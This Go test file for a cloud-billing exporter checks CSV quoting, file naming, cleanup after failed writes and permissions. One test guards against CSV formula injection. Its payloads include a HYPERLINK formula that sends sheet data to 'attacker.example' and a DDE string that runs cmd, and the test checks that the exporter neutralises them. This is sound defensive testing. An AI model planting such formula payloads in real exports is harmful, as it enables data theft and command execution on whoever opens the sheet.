// TestCSVFilesQuotesTheSeparator pins that a value holding the separator
// survives the round trip. Resource ids come from a cloud rather than from the
// engine, and one holding a comma has to reach an importer as the one field it
// is rather than as two.
func TestCSVFilesQuotesTheSeparator(t *testing.T) {
	dir := t.TempDir()
	run := regularRun(t)
	record := run.Rated[0]
	record.Resource.ResourceID = "abc,123"
	run.Rated = []export.RatedRecord{record}

	if err := csvFiles(dir).Export(t.Context(), run); err != nil {
		t.Fatalf("Export() error = %v, want nil", err)
	}

	file, err := os.Open(filepath.Join(dir, ratedFile))
	if err != nil {
		t.Fatalf("opening %s: %v", ratedFile, err)
	}
	defer func() { _ = file.Close() }()

	rows, err := csv.NewReader(file).ReadAll()
	if err != nil {
		t.Fatalf("reading %s back: %v", ratedFile, err)
	}
	if len(rows) != 2 {
		t.Fatalf("%s holds %d rows, want the header and one record", ratedFile, len(rows))
	}
	// Column nine is resource_id. csv.Reader holds every row to the header's
	// field count, so a separator that leaked would have failed the read above.
	if got := rows[1][8]; got != "abc,123" {
		t.Errorf("resource_id = %q, want %q", got, "abc,123")
	}
}

// TestCSVFilesRefusesAFormulaToTheSpreadsheet pins what the identifier columns
// carry. Every one of them is free text a collector's event stream carried in,
// bounded by nothing but a length, and the application is what a tenant typed
// into the metadata of an instance or a volume. rated.csv is written to be
// imported into an ERP and opened in Excel or LibreOffice, where a value that
// starts with =, +, -, @, a tab or a carriage return is evaluated as a formula:
// HYPERLINK and WEBSERVICE exfiltrate the sheet, and DDE runs a command on the
// finance workstation. Quoting is not the answer, because both programs strip
// the quotes and evaluate what is inside, which is why the value is prefixed
// with the apostrophe both of them read as "this is text".
func TestCSVFilesRefusesAFormulaToTheSpreadsheet(t *testing.T) {
	// One payload per prefix a spreadsheet evaluates on, in the column an event
	// carried it into.
	const (
		formula  = `=HYPERLINK("http://attacker.example/"&A1,"invoice")`
		command  = `@SUM(1+9)*cmd|' /c calc'!A1`
		plus     = "+1+1"
		minus    = "-1+1"
		tabbed   = "\t=1+1"
		returned = "\r=1+1"
	)

	cases := []struct {
		name   string
		column int
		set    func(record *export.RatedRecord, value string)
	}{
		{name: "cloud", column: 5, set: func(r *export.RatedRecord, v string) { r.Resource.Cloud = v }},
		{name: "platform", column: 6, set: func(r *export.RatedRecord, v string) { r.Resource.Platform = v }},
		{name: "resource_type", column: 7, set: func(r *export.RatedRecord, v string) { r.Resource.ResourceType = v }},
		{name: "resource_id", column: 8, set: func(r *export.RatedRecord, v string) { r.Resource.ResourceID = v }},
		{name: "project_id", column: 9, set: func(r *export.RatedRecord, v string) { r.ProjectID = v }},
		{name: "state", column: 10, set: func(r *export.RatedRecord, v string) { r.State = v }},
		{name: "dimension", column: 13, set: func(r *export.RatedRecord, v string) { r.Dimension = v }},
		{name: "application", column: 17, set: func(r *export.RatedRecord, v string) { r.Application = v }},
	}

	for _, c := range cases {
		for _, value := range []string{formula, command, plus, minus, tabbed, returned} {
			t.Run(c.name+" holding "+value, func(t *testing.T) {
				dir := t.TempDir()
				run := regularRun(t)
				record := run.Rated[0]
				c.set(&record, value)
				run.Rated = []export.RatedRecord{record}

				if err := csvFiles(dir).Export(t.Context(), run); err != nil {
					t.Fatalf("Export() error = %v, want nil", err)
				}

				rows := readCSV(t, filepath.Join(dir, ratedFile))
				if len(rows) != 2 {
					t.Fatalf("%s holds %d rows, want the header and one record", ratedFile, len(rows))
				}
				// The value reaches an importer whole, under the prefix that keeps a
				// spreadsheet from evaluating it.
				if got, want := rows[1][c.column], "'"+value; got != want {
					t.Errorf("%s = %q, want %q", c.name, got, want)
				}
			})
		}
	}

	t.Run("a value no spreadsheet evaluates is carried as it is", func(t *testing.T) {
		dir := t.TempDir()
		run := regularRun(t)
		run.Rated[0].Application = "checkout"
		if err := csvFiles(dir).Export(t.Context(), run); err != nil {
			t.Fatalf("Export() error = %v, want nil", err)
		}

		rows := readCSV(t, filepath.Join(dir, ratedFile))
		if got, want := rows[1][8], instance.ResourceID; got != want {
			t.Errorf("resource_id = %q, want %q", got, want)
		}
		if got, want := rows[1][17], "checkout"; got != want {
			t.Errorf("application = %q, want %q", got, want)
		}
		if got, want := rows[2][17], "untagged"; got != want {
			t.Errorf("application of the next record = %q, want %q", got, want)
		}
	})

	t.Run("a delta's identifiers are prefixed too", func(t *testing.T) {
		dir := t.TempDir()
		run := correctionRun(t)
		entry := run.Deltas[0]
		entry.ResourceID = formula
		entry.Application = formula
		run.Deltas = []export.Delta{entry}

		if err := csvFiles(dir).Export(t.Context(), run); err != nil {
			t.Fatalf("Export() error = %v, want nil", err)
		}

		rows := readCSV(t, filepath.Join(dir, deltasFile))
		if len(rows) != 2 {
			t.Fatalf("%s holds %d rows, want the header and one delta", deltasFile, len(rows))
		}
		// Column seven is resource_id of the deltas header, and column fourteen,
		// the last one, is application.
		if got, want := rows[1][7], "'"+formula; got != want {
			t.Errorf("resource_id = %q, want %q", got, want)
		}
		if got, want := rows[1][14], "'"+formula; got != want {
			t.Errorf("application = %q, want %q", got, want)
		}
	})

	t.Run("the delta of a credit keeps its minus", func(t *testing.T) {
		dir := t.TempDir()
		if err := csvFiles(dir).Export(t.Context(), correctionRun(t)); err != nil {
			t.Fatalf("Export() error = %v, want nil", err)
		}

		rows := readCSV(t, filepath.Join(dir, deltasFile))
		// Column twelve is delta. It is a number, so it does not go through the
		// prefix: a leading minus there is the sign of the credit.
		if got, want := rows[1][12], "-9.60"; got != want {
			t.Errorf("delta = %q, want %q", got, want)
		}
	})
}

// TestJSONFilesNamesTwoStatementsOneFileSystemHoldsAsOneApart pins what two
// keys that differ only in ASCII case export to. The names keep that case, and
// APFS, SMB and NTFS resolve both to one file, so the second rename would
// replace the first project's document while run.json went on naming both: one
// project billed twice, the other not at all, and no error anywhere. A project
// id is free text, so the pair is valid input rather than a corrupt one: the
// second document takes its digest name, which no fold collides with, and the
// month is exported rather than refused over one file name.
func TestJSONFilesNamesTwoStatementsOneFileSystemHoldsAsOneApart(t *testing.T) {
	dir := filepath.Join(t.TempDir(), "out")
	run := regularRun(t)
	document := fixture(t, "statements", "power_cycle.json")
	run.Statements = []statements.Statement{{
		Key:      statements.Key("os-prod", "Proj-A"),
		Document: document,
		Total:    decimal.RequireFromString("1.00"),
		Currency: currency,
	}, {
		Key:      statements.Key("os-prod", "proj-a"),
		Document: document,
		Total:    decimal.RequireFromString("2.00"),
		Currency: currency,
	}}

	if err := jsonFiles(dir).Export(t.Context(), run); err != nil {
		t.Fatalf("Export() error = %v, want nil", err)
	}

	var index struct {
		Statements []struct {
			File      string      `json:"file"`
			ProjectID string      `json:"project_id"`
			Total     json.Number `json:"total"`
		} `json:"statements"`
	}
	if err := json.Unmarshal(read(t, filepath.Join(dir, runFile)), &index); err != nil {
		t.Fatalf("decoding %s: %v", runFile, err)
	}
	if len(index.Statements) != 2 {
		t.Fatalf("%s names %d statements, want both of the pair", runFile, len(index.Statements))
	}
	first, second := index.Statements[0], index.Statements[1]

	// Only the second of the pair gives up the name its key renders, and what it
	// takes instead is one no fold of the first collides with.
	if want := export.DocumentFileName(runs.KindRegular, run.Statements[0].Key); first.File != want {
		t.Errorf("%s names the file %q, want %q", runFile, first.File, want)
	}
	if strings.EqualFold(first.File, second.File) {
		t.Errorf("%s names %q and %q, which are one file on a case-insensitive filesystem",
			runFile, first.File, second.File)
	}
	// Both documents are in the directory, and each of them is attributed by the
	// index rather than by its name: a digest-named document bills the project
	// run.json names beside it.
	assertNames(t, dir, []string{runFile, kickbacksJSONFile, first.File, second.File})
	for i, want := range []struct{ projectID, total string }{
		{projectID: "Proj-A", total: "1.00"},
		{projectID: "proj-a", total: "2.00"},
	} {
		if entry := index.Statements[i]; entry.ProjectID != want.projectID || entry.Total.String() != want.total {
			t.Errorf("%s names the project %q with the total %s under %q, want %q and %s",
				runFile, entry.ProjectID, entry.Total, entry.File, want.projectID, want.total)
		}
	}
}

// TestJSONFilesNamesTwoRollupsOneFileSystemHoldsAsOneApart pins the pair above
// for two targets rather than two projects. A meta-project id is free text the
// registry carries, so two of them that differ only in ASCII case are valid
// input, and the second rename would replace the first group's document while
// run.json went on naming both: one customer would be reported the other's
// total. The second document takes its digest name, which no fold collides with.
func TestJSONFilesNamesTwoRollupsOneFileSystemHoldsAsOneApart(t *testing.T) {
	dir := filepath.Join(t.TempDir(), "out")
	run := regularRun(t)
	// In this order rather than sorted: the writer renders the groups the way the
	// rollup hands them over, and the first of the pair is the one that keeps the
	// name its key renders.
	run.Rollup = &export.Rollup{
		RelationType: "member_of",
		Groups: []export.RollupGroup{{
			Key:       statements.Key("meta", "Customer-A"),
			Cloud:     "meta",
			ProjectID: "Customer-A",
			Platform:  "meta",
			Members: []export.RollupMember{{
				StatementKey: drStatementKey,
				Cloud:        "os-dr",
				ProjectID:    "proj-789",
				Total:        decimal.RequireFromString("22.32"),
				Currency:     currency,
			}},
			Total:    decimal.RequireFromString("22.32"),
			Currency: currency,
		}, {
			Key:       statements.Key("meta", "customer-a"),
			Cloud:     "meta",
			ProjectID: "customer-a",
			Platform:  "meta",
			Members: []export.RollupMember{{
				StatementKey: statementKey,
				Cloud:        "os-prod",
				ProjectID:    projectID,
				Total:        decimal.RequireFromString("128.45"),
				Currency:     currency,
			}},
			Total:    decimal.RequireFromString("128.45"),
			Currency: currency,
		}},
	}

	if err := jsonFiles(dir).Export(t.Context(), run); err != nil {
		t.Fatalf("Export() error = %v, want nil", err)
	}

	var index struct {
		Rollup struct {
			Documents []struct {
				File      string      `json:"file"`
				ProjectID string      `json:"project_id"`
				Total     json.Number `json:"total"`
			} `json:"documents"`
		} `json:"rollup"`
	}
	if err := json.Unmarshal(read(t, filepath.Join(dir, runFile)), &index); err != nil {
		t.Fatalf("decoding %s: %v", runFile, err)
	}
	if len(index.Rollup.Documents) != 2 {
		t.Fatalf("%s names %d rollup documents, want both of the pair", runFile, len(index.Rollup.Documents))
	}
	first, second := index.Rollup.Documents[0], index.Rollup.Documents[1]

	if want := export.RollupFileName(statements.Key("meta", "Customer-A")); first.File != want {
		t.Errorf("%s names the file %q, want %q", runFile, first.File, want)
	}
	if strings.EqualFold(first.File, second.File) {
		t.Errorf("%s names %q and %q, which are one file on a case-insensitive filesystem",
			runFile, first.File, second.File)
	}
	// Both documents are in the directory beside the statements they sum, and
	// each target is named by the index rather than by its file.
	assertNames(t, dir, []string{
		runFile, kickbacksJSONFile, drStatementFile, statementFile, first.File, second.File,
	})
	for i, want := range []struct{ projectID, total string }{
		{projectID: "Customer-A", total: "22.32"},
		{projectID: "customer-a", total: "128.45"},
	} {
		if entry := index.Rollup.Documents[i]; entry.ProjectID != want.projectID || entry.Total.String() != want.total {
			t.Errorf("%s names the target %q with the total %s under %q, want %q and %s",
				runFile, entry.ProjectID, entry.Total, entry.File, want.projectID, want.total)
		}
	}
}

// TestJSONFilesRendersTheAbsentValuesAsNull pins what run.json carries for a run
// whose row holds NULL under the three nullable columns. A regular run corrects
// nothing, a run of a period no model priced carries no version, and a run that
// did not get to the end of its pass has no completion: each of them renders as
// null rather than as an empty string, or as the zero timestamp an ERP would
// read as a real completion date.
func TestJSONFilesRendersTheAbsentValuesAsNull(t *testing.T) {
	dir := t.TempDir()
	run := regularRun(t)
	run.PricingVersion = ""
	run.CompletedAt = time.Time{}

	if err := jsonFiles(dir).Export(t.Context(), run); err != nil {
		t.Fatalf("Export() error = %v, want nil", err)
	}

	body := string(read(t, filepath.Join(dir, runFile)))
	for _, want := range []string{
		`"corrects_run_id": null`,
		`"pricing_version": null`,
		`"completed_at": null`,
	} {
		if !strings.Contains(body, want) {
			t.Errorf("%s =\n%s\nwant it to carry %s", runFile, body, want)
		}
	}
}

// TestExportRemovesWhatItWroteWhenAWriteFails pins what a directory holds after
// a write that failed halfway. The volume filling up, a quota running out, or a
// name the filesystem refuses all land here, and a drop directory left holding
// the documents up to the bad one, with no index beside them, is one an ERP
// bills those projects from without anything saying the rest are missing.
func TestExportRemovesWhatItWroteWhenAWriteFails(t *testing.T) {
	cases := []struct {
		name    string
		writer  func(dir string) export.BillingExporter
		run     func(t *testing.T) export.Run
		blocked string
		removed string
	}{
		{
			name:    "the JSON writer over a run of two statements",
			writer:  jsonFiles,
			run:     regularRun,
			blocked: statementFile,
			removed: drStatementFile,
		},
		{
			name:    "the JSON writer over an index that fails",
			writer:  jsonFiles,
			run:     regularRun,
			blocked: runFile,
			removed: statementFile,
		},
		{
			name:    "the CSV writer over a correction",
			writer:  csvFiles,
			run:     correctionRun,
			blocked: deltasFile,
			removed: ratedFile,
		},
		{
			name:    "the JSON writer over a settlement that fails",
			writer:  jsonFiles,
			run:     regularRun,
			blocked: kickbacksJSONFile,
			removed: statementFile,
		},
		{
			name:    "the CSV writer over a settlement that fails",
			writer:  csvFiles,
			run:     correctionRun,
			blocked: kickbacksCSVFile,
			removed: deltasFile,
		},
		{
			name:    "the JSON writer over a rollup document that fails",
			writer:  jsonFiles,
			run:     rollupRun,
			blocked: rollupAlphaFile,
			removed: statementFile,
		},
	}

	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			dir := t.TempDir()
			// A directory under the name the second file takes: the rename onto it
			// fails the way a full volume fails, and it fails after the first file
			// is already in place.
			if err := os.Mkdir(filepath.Join(dir, c.blocked), 0o700); err != nil {
				t.Fatalf("blocking %s: %v", c.blocked, err)
			}

			err := c.writer(dir).Export(t.Context(), c.run(t))
			if err == nil {
				t.Fatalf("Export() error = nil, want the blocked write reported")
			}
			if want := "writing " + filepath.Join(dir, c.blocked) + ":"; !strings.Contains(err.Error(), want) {
				t.Errorf("Export() error = %v, want it to name %q", err, want)
			}
			// Only what was planted is left: the file the export had already
			// written is gone, and so is every temporary file.
			assertNames(t, dir, []string{c.blocked})
		})
	}
}

// TestExportRemovesWhatItWroteWhenTheDirectorySyncFails pins that the sync of
// the output directory is under the same rule as every other write: an export
// that reports an error leaves nothing behind. The sync fails after every
// document and the index are renamed into place, so what it would leave is a
// complete, importable export beside a non-zero exit — the ERP bills the month
// off the drop directory while the operator, told the export failed, re-runs
// it, and the month is billed twice. EIO from a device that reports a writeback
// error once, ENOSPC from delayed allocation, and EIO or EPERM from the FUSE
// daemon behind a mounted drop directory all land here.
func TestExportRemovesWhatItWroteWhenTheDirectorySyncFails(t *testing.T) {
	if os.Geteuid() == 0 {
		t.Skip("root opens a directory whose mode forbids it")
	}

	for _, c := range writers() {
		t.Run(c.name, func(t *testing.T) {
			dir := t.TempDir()
			// Write and search, without read: creating, renaming and removing a
			// name in the directory all work, and the open the sync needs does
			// not. It is the one failure of the sync a test can ask for.
			if err := os.Chmod(dir, 0o300); err != nil {
				t.Fatalf("closing the directory to reads: %v", err)
			}
			// TempDir removes the directory when the test ends, which the mode
			// above forbids. Cleanups run in reverse order, so this one is first.
			t.Cleanup(func() { _ = os.Chmod(dir, 0o700) })

			err := c.writer(dir).Export(t.Context(), c.run(t))
			if err == nil {
				t.Fatalf("Export() error = nil, want the directory sync reported")
			}
			if want := "writing the output directory " + dir + ":"; !strings.Contains(err.Error(), want) {
				t.Errorf("Export() error = %v, want it to name %q", err, want)
			}

			if err := os.Chmod(dir, 0o700); err != nil {
				t.Fatalf("re-opening the directory to reads: %v", err)
			}
			assertNames(t, dir, nil)
		})
	}
}

// TestDocumentFileName pins the names documents are written under: which kind
// of document a file holds, and that two projects never meet in one name. The
// key of a statement escapes its two halves, and the file name escapes that key
// again, which is what keeps the pairs apart.
func TestDocumentFileName(t *testing.T) {
	t.Run("a regular run writes statements", func(t *testing.T) {
		got := export.DocumentFileName(runs.KindRegular, statementKey)
		if got != statementFile {
			t.Errorf("DocumentFileName() = %q, want %q", got, statementFile)
		}
	})

	t.Run("a correction writes credit notes", func(t *testing.T) {
		got := export.DocumentFileName(runs.KindCorrection, statementKey)
		if got != creditNoteFile {
			t.Errorf("DocumentFileName() = %q, want %q", got, creditNoteFile)
		}
	})

	t.Run("two pairs that hold a slash get two names", func(t *testing.T) {
		// The cloud carries the separator in the first pair and the project in the
		// second. Both render one key, and the keys render one name each.
		first := export.DocumentFileName(runs.KindRegular, statements.Key("os-prod/a", "b"))
		second := export.DocumentFileName(runs.KindRegular, statements.Key("os-prod", "a/b"))

		if want := "statement-os-prod%252Fa%2Fb.json"; first != want {
			t.Errorf("DocumentFileName() = %q, want %q", first, want)
		}
		if want := "statement-os-prod%2Fa%252Fb.json"; second != want {
			t.Errorf("DocumentFileName() = %q, want %q", second, want)
		}
		if first == second {
			t.Errorf("both pairs render %q, want one name each", first)
		}
	})

	t.Run("a key past what a file name holds is named after its digest", func(t *testing.T) {
		// nameMax is what POSIX guarantees a file name holds, and what ext4, XFS
		// and APFS all give. os.CreateTemp appends a pattern to the name before
		// the rename, so a name has to stay under it with room to spare.
		const nameMax = 255

		first := export.DocumentFileName(runs.KindRegular, statements.Key("os-prod", strings.Repeat("p", 500)))
		second := export.DocumentFileName(runs.KindRegular, statements.Key("os-prod", strings.Repeat("q", 500)))
		note := export.DocumentFileName(runs.KindCorrection, statements.Key("os-prod", strings.Repeat("p", 500)))

		for _, got := range []string{first, second, note} {
			if len(got) >= nameMax {
				t.Errorf("DocumentFileName() = %q, which is %d bytes and past the %d a name holds",
					got, len(got), nameMax)
			}
			if !strings.HasSuffix(got, ".json") {
				t.Errorf("DocumentFileName() = %q, want it to end in .json", got)
			}
		}
		if first == second {
			t.Errorf("two project ids render %q, want one name each", first)
		}
		// The prefix still says which of the two kinds of document a file holds.
		if !strings.HasPrefix(first, "statement-") || !strings.HasPrefix(note, "credit-note-") {
			t.Errorf("DocumentFileName() = %q and %q, want the statement and the credit note prefix",
				first, note)
		}
		// The name is a function of the key: exporting one finalized run twice
		// yields the same file either way.
		if again := export.DocumentFileName(runs.KindRegular, statements.Key("os-prod",
			strings.Repeat("p", 500))); again != first {
			t.Errorf("DocumentFileName() = %q on the second call, want the %q of the first", again, first)
		}
	})
}

// TestJSONFilesWritesAnIdentifierNoFileNameHolds pins that one over-long
// project id costs an export nothing. Ingest bounds a project id at 512
// characters and nothing bounds it further, while the escaping the file name
// goes through multiplies it and NAME_MAX is 255 bytes: without a fallback the
// document's temporary file is refused with ENAMETOOLONG, and every JSON export
// of every run that bills that project dies, with no way to get the other
// statements of the month out. The digest is what keeps the month exportable,
// and run.json names the cloud and the project id beside the file, so the pair
// such a document bills is still read off the index.
func TestJSONFilesWritesAnIdentifierNoFileNameHolds(t *testing.T) {
	dir := t.TempDir()
	longProjectID := strings.Repeat("p", 500)
	run := regularRun(t)
	run.Statements = []statements.Statement{{
		Key:      statements.Key("os-prod", longProjectID),
		Document: fixture(t, "statements", "power_cycle.json"),
		Total:    decimal.RequireFromString("128.45"),
		Currency: currency,
	}}

	if err := jsonFiles(dir).Export(t.Context(), run); err != nil {
		t.Fatalf("Export() error = %v, want nil", err)
	}

	files := names(t, dir)
	if len(files) != 3 {
		t.Fatalf("the directory holds %v, want run.json, kickbacks.json and the one document", files)
	}
	var index struct {
		Statements []struct {
			File      string `json:"file"`
			Cloud     string `json:"cloud"`
			ProjectID string `json:"project_id"`
		} `json:"statements"`
	}
	if err := json.Unmarshal(read(t, filepath.Join(dir, runFile)), &index); err != nil {
		t.Fatalf("decoding %s: %v", runFile, err)
	}
	if len(index.Statements) != 1 {
		t.Fatalf("%s names %d statements, want one", runFile, len(index.Statements))
	}
	entry := index.Statements[0]
	if entry.Cloud != "os-prod" || entry.ProjectID != longProjectID {
		t.Errorf("%s names the pair %q, %q, want %q and the project id the statement carries",
			runFile, entry.Cloud, entry.ProjectID, "os-prod")
	}
	if _, err := os.Stat(filepath.Join(dir, entry.File)); err != nil {
		t.Errorf("os.Stat(%s) error = %v, want the document the index points at", entry.File, err)
	}
}

// TestJSONFilesRefusals pins what a statement nothing can be rendered from does
// to an export: it is refused by naming the statement, and it leaves neither a
// directory nor a file behind. Everything is rendered before anything is
// written, so an export that reported an error wrote nothing, and nobody hands
// an ERP the half of a month that happened to render.
func TestJSONFilesRefusals(t *testing.T) {
	cases := []struct {
		name     string
		key      string
		document string
	}{
		{
			name:     "a document that is not an object",
			key:      statementKey,
			document: `[1,2]`,
		},
		{
			name: "a document holding a field the type does not have",
			key:  statementKey,
			document: `{"billing_period":{"from":"2026-03-01T00:00:00Z","to":"2026-04-01T00:00:00Z"},` +
				`"project_id":"proj-456","invoice_number":"2026-03-0001"}`,
		},
		{
			name:     "a key that is not cloud/project",
			key:      "proj-456",
			document: `{"project_id":"proj-456"}`,
		},
	}

	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			dir := filepath.Join(t.TempDir(), "out")
			run := regularRun(t)
			run.Statements = []statements.Statement{{
				Key:      c.key,
				Document: []byte(c.document),
				Total:    decimal.RequireFromString("128.45"),
				Currency: currency,
			}}

			err := jsonFiles(dir).Export(t.Context(), run)
			if err == nil {
				t.Fatalf("Export() error = nil, want the statement refused")
			}
			if !strings.Contains(err.Error(), c.key) {
				t.Errorf("Export() error = %v, want it to name the statement %s", err, c.key)
			}
			if _, err := os.Stat(dir); !errors.Is(err, fs.ErrNotExist) {
				t.Errorf("the output directory exists and holds %v, want nothing written", names(t, dir))
			}
		})
	}
}

// TestRenderStatement pins the bytes one statement renders to against the file
// the JSON writer puts it in, which TestExportGolden pins in turn. A reader
// that shows a statement's file calls this rather than JSONFiles, so a
// difference here is a page showing a file no export writes.
func TestRenderStatement(t *testing.T) {
	cases := []struct {
		name   string
		run    func(t *testing.T) export.Run
		golden string
	}{
		{name: "the statements of a regular run", run: regularRun, golden: "regular"},
		{name: "the credit note of a correction", run: correctionRun, golden: "correction"},
	}

	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			run := c.run(t)
			for _, statement := range run.Statements {
				got, err := export.RenderStatement(run.ID, run.Kind, statement)
				if err != nil {
					t.Fatalf("RenderStatement(%s) error = %v, want nil", statement.Key, err)
				}
				file := export.DocumentFileName(run.Kind, statement.Key)
				want := read(t, filepath.Join("testdata", "golden", c.golden, file))
				if !bytes.Equal(got, want) {
					t.Errorf("RenderStatement(%s) =\n%s\nwant %s\n%s", statement.Key, got, file, want)
				}
			}
		})
	}

	// A line item stored before it named its application. Documents are
	// immutable, so this is what a finalized month holds for good, and a reader
	// that shows one shows the file that was exported then. testdata/legacy holds
	// the documents and the files of that release. They are frozen: a change to
	// the document format changes the golden files and leaves these alone.
	legacy := []struct {
		name   string
		run    func(t *testing.T) export.Run
		stored string
	}{
		{name: "a statement stored without an application", run: regularRun, stored: "power_cycle.json"},
		{name: "a credit note stored without an application", run: correctionRun, stored: "credit_note_power_cycle.json"},
	}
	for _, c := range legacy {
		t.Run(c.name, func(t *testing.T) {
			run := c.run(t)
			statement := run.Statements[len(run.Statements)-1]
			statement.Document = read(t, filepath.Join("testdata", "legacy", c.stored))

			got, err := export.RenderStatement(run.ID, run.Kind, statement)
			if err != nil {
				t.Fatalf("RenderStatement() error = %v, want nil", err)
			}
			file := export.DocumentFileName(run.Kind, statement.Key)
			if want := read(t, filepath.Join("testdata", "legacy", file)); !bytes.Equal(got, want) {
				t.Errorf("RenderStatement() =\n%s\nwant %s\n%s", got, file, want)
			}
			if bytes.Contains(got, []byte("application")) {
				t.Errorf("RenderStatement() =\n%s\nwant no application: the stored document names none", got)
			}
		})
	}

	t.Run("a document stored in another member order", func(t *testing.T) {
		run := regularRun(t)
		statement := run.Statements[1]
		statement.Document = reordered(t, statement.Document)

		got, err := export.RenderStatement(run.ID, run.Kind, statement)
		if err != nil {
			t.Fatalf("RenderStatement() error = %v, want nil", err)
		}
		if want := read(t, filepath.Join("testdata", "golden", "regular", statementFile)); !bytes.Equal(got, want) {
			t.Errorf("RenderStatement() =\n%s\nwant\n%s", got, want)
		}
	})

	t.Run("a document holding a field the type does not have", func(t *testing.T) {
		run := regularRun(t)
		statement := run.Statements[1]
		statement.Document = []byte(`{"project_id":"proj-456","invoice_number":"2026-03-0001"}`)

		_, err := export.RenderStatement(run.ID, run.Kind, statement)
		if err == nil {
			t.Fatal("RenderStatement() error = nil, want the document refused")
		}
		for _, want := range []string{statementKey, regularRunID.String(), "invoice_number"} {
			if !strings.Contains(err.Error(), want) {
				t.Errorf("RenderStatement() error = %v, want it to name %s", err, want)
			}
		}
	})
}

// reordered is a document with its members in another order and without its
// whitespace, the way JSONB hands a stored one back in an order of its own:
// here the keys of every object sorted by their bytes. The numbers keep the
// text they were stored as, so only the order and the layout differ.
func reordered(t *testing.T, document []byte) []byte {
	t.Helper()

	decoder := json.NewDecoder(bytes.NewReader(document))
	decoder.UseNumber()
	var value any
	if err := decoder.Decode(&value); err != nil {
		t.Fatalf("decoding the document: %v", err)
	}
	body, err := json.Marshal(value)
	if err != nil {
		t.Fatalf("encoding the document: %v", err)
	}
	if bytes.Equal(body, document) {
		t.Fatal("the document came back in the order it was stored in")
	}
	return body
}

// TestQuantity pins the number a rated record is shown at, which rated.csv and
// the Reporting API both read through this function: the dimension read out of
// the stored usage object and rounded to four places, zero for a dimension the
// object does not hold, and an error for a usage that is not a JSON object.
func TestQuantity(t *testing.T) {
	cases := []struct {
		name      string
		usage     string
		dimension string
		want      string
		wantErr   bool
	}{
		{name: "a number the object holds", usage: `{"vcpus": 4}`, dimension: "vcpus", want: "4.0000"},
		{name: "a number past four places", usage: `{"egress_gb": 1.23456}`, dimension: "egress_gb", want: "1.2346"},
		{name: "a dimension the object does not hold", usage: `{"vcpus": 4}`, dimension: "ram_gb", want: "0.0000"},
		{
			name:  "an integer past what a float64 holds exactly",
			usage: `{"bytes": 9007199254740993}`, dimension: "bytes", want: "9007199254740993.0000",
		},
		{name: "the empty object", usage: `{}`, dimension: "vcpus", want: "0.0000"},
		{name: "a usage that is not JSON", usage: `vcpus=4`, dimension: "vcpus", wantErr: true},
		{name: "a usage that is not an object", usage: `[1,2]`, dimension: "vcpus", wantErr: true},
		{name: "no usage at all", usage: ``, dimension: "vcpus", wantErr: true},
	}

	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			got, err := export.Quantity([]byte(c.usage), c.dimension)
			if c.wantErr {
				if err == nil {
					t.Fatalf("Quantity(%q) = %s, want an error", c.usage, got)
				}
				return
			}
			if err != nil {
				t.Fatalf("Quantity(%q) error = %v, want nil", c.usage, err)
			}
			if rendered := got.StringFixed(4); rendered != c.want {
				t.Errorf("Quantity(%q, %q) = %s, want %s", c.usage, c.dimension, rendered, c.want)
			}
		})
	}
}

// TestExportable pins which run statuses an export is produced from: the two
// that bill, and none of the three a period keeps for audit.
func TestExportable(t *testing.T) {
	for status, want := range map[string]bool{
		"completed":  true,
		"finalized":  true,
		"running":    false,
		"failed":     false,
		"superseded": false,
	} {
		if got := export.Exportable(status); got != want {
			t.Errorf("Exportable(%q) = %t, want %t", status, got, want)
		}
	}
}

// TestExportOntoAFile pins what an --out that names an existing file reports.
// The path is an operator's, and mkdir is the first thing either writer does
// with it, so the error names the directory it could not create and carries the
// ENOTDIR the filesystem gave.
func TestExportOntoAFile(t *testing.T) {
	for _, c := range writers() {
		t.Run(c.name, func(t *testing.T) {
			path := filepath.Join(t.TempDir(), "out")
			if err := os.WriteFile(path, []byte("a file where a directory was meant\n"), 0o600); err != nil {
				t.Fatalf("planting the file: %v", err)
			}

			err := c.writer(path).Export(t.Context(), c.run(t))
			if err == nil {
				t.Fatalf("Export() error = nil, want the directory refused")
			}
			if want := "creating the output directory " + path; !strings.Contains(err.Error(), want) {
				t.Errorf("Export() error = %v, want it to start with %q", err, want)
			}
			if !errors.Is(err, syscall.ENOTDIR) {
				t.Errorf("Export() error = %v, want it to carry ENOTDIR", err)
			}
		})
	}
}

// TestExportIntoAWriteProtectedDirectory pins what an export that cannot write
// reports and what it leaves: the error names the file it was writing, and the
// temporary file it had opened is gone. A directory left holding a .tmp is one
// somebody has to clean up before the next export reads clean.
func TestExportIntoAWriteProtectedDirectory(t *testing.T) {
	if os.Geteuid() == 0 {
		t.Skip("root writes into a directory whose mode forbids it")
	}

	for _, c := range writers() {
		t.Run(c.name, func(t *testing.T) {
			dir := t.TempDir()
			if err := os.Chmod(dir, 0o500); err != nil {
				t.Fatalf("write-protecting the directory: %v", err)
			}
			// TempDir removes the directory when the test ends, which the mode
			// above forbids. Cleanups run in reverse order, so this one is first.
			t.Cleanup(func() { _ = os.Chmod(dir, 0o700) })

			err := c.writer(dir).Export(t.Context(), c.run(t))
			if err == nil {
				t.Fatalf("Export() error = nil, want the write refused")
			}
			if want := "writing " + filepath.Join(dir, c.first) + ":"; !strings.Contains(err.Error(), want) {
				t.Errorf("Export() error = %v, want it to name %q", err, want)
			}
			if got := names(t, dir); len(got) != 0 {
				t.Errorf("the directory holds %v, want nothing, a temporary file included", got)
			}
		})
	}
}

// TestExportModes pins the permissions an export carries. A billing artifact
// names every project of an installation and what it was invoiced, so the
// directory is the exporting user's own and so is every file in it. The run
// carries a rollup, which puts the group documents and rollup.csv under the
// check as well: a group's document names every project under one customer and
// what each of them was billed. That is why every writer exports rollupRun
// rather than the run of its case: the table's regular run would leave the
// rollup files out, and rollupRun carries the member_of rollup the workbook
// writer needs.
func TestExportModes(t *testing.T) {
	for _, c := range writers() {
		t.Run(c.name, func(t *testing.T) {
			dir := filepath.Join(t.TempDir(), "out")
			if err := c.writer(dir).Export(t.Context(), rollupRun(t)); err != nil {
				t.Fatalf("Export() error = %v, want nil", err)
			}

			assertMode(t, dir, 0o700)
			files := names(t, dir)
			if len(files) == 0 {
				t.Fatalf("the export wrote no file")
			}
			for _, file := range files {
				assertMode(t, filepath.Join(dir, file), 0o600)
			}
		})
	}
}

// TestDiffKickbacks pins what a correction settles for a partner. A partner is
// paid on the finalized month and again on its correction, so what the
// correction owes is the difference to what the corrected run already settled,
// under the key the credit note is diffed by: a kickback the correction dropped
